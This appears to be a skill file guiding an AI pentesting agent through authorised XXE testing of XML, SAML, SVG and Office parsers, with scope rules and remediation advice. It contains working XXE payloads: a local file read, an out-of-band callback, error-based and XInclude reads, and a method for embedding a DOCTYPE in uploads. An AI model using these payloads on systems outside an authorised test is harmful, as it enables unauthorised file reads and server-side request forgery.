---
name: xxe-testing
description: Use when the target parses XML you influence — XML/SOAP APIs, JSON endpoints that accept XML, SAML, SVG or Office uploads. Harmless file reads, out-of-band detection, XInclude, no entity-expansion DoS.
---

# XML external entities (XXE)

## Ground rules

- Scope, rate limits, the proxy flag of each tool and safe defaults come from the **pentest-tools** skill. Load it before the first tool run.
- `curl` and Python `requests` already go through the recording proxy and trust its CA, so their exchanges can be cited later with `traffic_search`.
- A scanner hit is a lead. Reproduce it by hand, then save it with `report_finding` and cite the confirming request and response.
- **Harmless files only:** `/etc/hostname`, `/etc/os-release`, `C:/Windows/win.ini`. Don't read keys, configs with secrets or `/etc/shadow`.
- **No entity expansion attacks** (billion laughs, quadratic blowup): that is a denial of service.
- SSRF through XXE follows the **ssrf-testing** skill.

## Find XML parsers

- Endpoints that take XML already, and JSON endpoints that accept the same data as XML when you switch to `Content-Type: application/xml`.
- Uploads: SVG; DOCX/XLSX/PPTX (zip files with XML inside: `word/document.xml`, `[Content_Types].xml`); GPX/KML; feed imports.
- SAML responses in a single sign-on flow.

## Probes

1. **Are entities processed at all?**

   ```xml
   <!DOCTYPE r [<!ENTITY t "artex-xxe">]><r>&t;</r>
   ```

   `artex-xxe` in the response means the parser expands entities.
2. **External file, in-band** (where element content comes back):

   ```xml
   <?xml version="1.0"?>
   <!DOCTYPE r [<!ENTITY x SYSTEM "file:///etc/hostname">]>
   <r>&x;</r>
   ```

3. **Out-of-band** (nothing reflected): start `interactsh-client` (pentest-tools → Out-of-band) and use a parameter entity:

   ```xml
   <!DOCTYPE r [<!ENTITY % p SYSTEM "http://<oast-host>/xxe"> %p;]><r/>
   ```

   A hit proves the parser fetches external DTDs. Getting file content out of band needs a DTD hosted on a server you control — only if the task provides one. The callback alone proves XXE.
4. **Error-based:** a path built from an entity (`file:///nonexistent/&x;`) whose error message echoes the content — harmless files only.
5. **XInclude**, when you control only a value inside a document:

   ```xml
   <x xmlns:xi="http://www.w3.org/2001/XInclude"><xi:include parse="text" href="file:///etc/hostname"/></x>
   ```

6. **Office and SVG:** put the DOCTYPE into the XML part (`word/document.xml`, or the SVG root), re-zip, upload, then trigger the preview or conversion.

## Report

- Severity: local file read or SSRF — high; out-of-band DTD fetch only — medium; entities expanded but no external access — low.
- Include the request with the payload and the response or callback.
- Fix: disable DTDs and external entities in the parser (`disallow-doctype-decl` or the equivalent), prefer JSON, update XML libraries.
